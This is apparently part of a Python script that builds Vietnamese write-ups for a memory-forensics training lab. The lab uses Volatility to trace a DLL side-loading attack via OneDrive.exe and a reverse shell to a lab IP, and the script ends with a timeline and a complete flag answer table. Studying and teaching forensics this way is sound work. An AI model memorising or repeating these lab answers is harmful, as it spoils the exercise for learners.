               'Strings của DLL dump: `HERMES-SIDELOAD-VERSIONDLL-MARKER`, `SIDELOADED into PID=%lu (%s) via proxy version.dll`, `C:\\Windows\\System32\\version.dll` (forward export), `cmd.exe`, `192.168.145.128`, tức là **proxy DLL side-loading**.'],
        img=['b9_q08_solve1.png', 'b9_q08_solve2.png'],
        flag='T1574.002',
        src='Hijack Execution Flow: DLL Side-Loading. Ứng dụng hợp lệ (OneDrive.exe) nạp DLL độc hại đặt cùng thư mục.',
        extra=['Ghi chú: từ ATT&CK v17 (04/2025), T1574.002 được gộp vào T1574.001 "DLL". Nếu hệ thống dùng phiên bản mới thì thử `T1574.001`.']),
9: dict(art=['FILE_OBJECT trong RAM'],
        tool=['`windows.dlllist --pid 5152`, `windows.filescan`'],
        steps=['Đường dẫn DLL lấy từ `dlllist` (base 0x7ffcd1770000, size 0x41000).',
               '`filescan` thấy FILE_OBJECT `0x8c822dd09d50` → `\\Users\\revil\\AppData\\Local\\Microsoft\\OneDrive\\version.dll`.'],
        img=['b9_q09_solve1.png', 'b9_q08_solve1.png'],
        flag='C:\\Users\\revil\\AppData\\Local\\Microsoft\\OneDrive\\VERSION.dll',
        src='Cột `Path` của VERSION.dll trong `windows.dlllist --pid 5152`.'),
10: dict(art=['File VERSION.dll trong cache bộ nhớ'],
         tool=['`vol -f myimage.raw -o dump windows.dumpfiles --virtaddr 0x8c822dd09d50`, `sha256sum` / `Get-FileHash`'],
         steps=['Dump file object của VERSION.dll (offset lấy từ filescan). DataSectionObject báo lỗi, còn ImageSectionObject dump được `file.0x8c822dd09d50.0x8c822bed6880.ImageSectionObject.version.dll.img` (47616 bytes).',
                'Tính SHA256 của file dump.'],
         img=['b9_q10_solve1.png'],
         flag='d575546f42def34ca1a26c11da35f85b38da2364dc4678b40d09c6ce2c740944',
         src='SHA256 của ImageSectionObject dump ra từ RAM.',
         extra=['⚠️ Lưu ý: trang đầu (PE header) của DLL không còn resident trong RAM (file dump bắt đầu bằng byte 0), và DataSectionObject không dump được. Vì vậy hash trên có thể **khác** hash file gốc trên đĩa. Nếu hệ thống không chấp nhận, cần file gốc (ví dụ từ ổ đĩa/triage) để tính lại.']),
}

S9 = '''
| Thời gian (UTC, 2026-10-30) | Sự kiện | Nguồn |
|---|---|---|
| trước đó | Attacker đặt proxy `VERSION.dll` vào `C:\\Users\\revil\\AppData\\Local\\Microsoft\\OneDrive\\` | filescan, dlllist |
| 11:24:49 | Task Scheduler (svchost netsvcs 456) chạy `OneDrive.exe /background` (PID 5152) → nạp VERSION.dll giả (DLL side-loading, T1574.002) | pstree, dlllist |
| 11:27:08 | Thử kết nối tới 192.168.145.128:4446 (CLOSED) | netscan |
| 11:27:30 | Reverse shell: kết nối ESTABLISHED tới 192.168.145.128:4446, sinh `cmd.exe` 6736 (+ conhost 2264) | netscan, pstree |
| 11:29:59 | Dump RAM bằng winpmem trên `DESKTOP-S2PQN78` | windows.info |

**Bảng flag**

| Câu | Flag |
|---|---|
| 1 | `2026-10-30 11:29:59` |
| 2 | `DESKTOP-S2PQN78` |
| 3 | `192.168.145.128:4446` |
| 4 | `5152` |
| 5 | `OneDrive.exe` |
| 6 | `2026-10-30 11:24:49` |
| 7 | `6736` |
| 8 | `T1574.002` |
| 9 | `C:\\Users\\revil\\AppData\\Local\\Microsoft\\OneDrive\\VERSION.dll` |
| 10 | `d575546f42def34ca1a26c11da35f85b38da2364dc4678b40d09c6ce2c740944` (hash bản dump từ RAM) |
'''

fill('Buoi6-7_No-Sysmon-No-Incident-Hunter.md', 'b67', B67, S67)
fill('Buoi8_Linux-Forensics.md', 'b8', B8, S8)
fill('Buoi9_Parasite.md', 'b9', B9, S9)
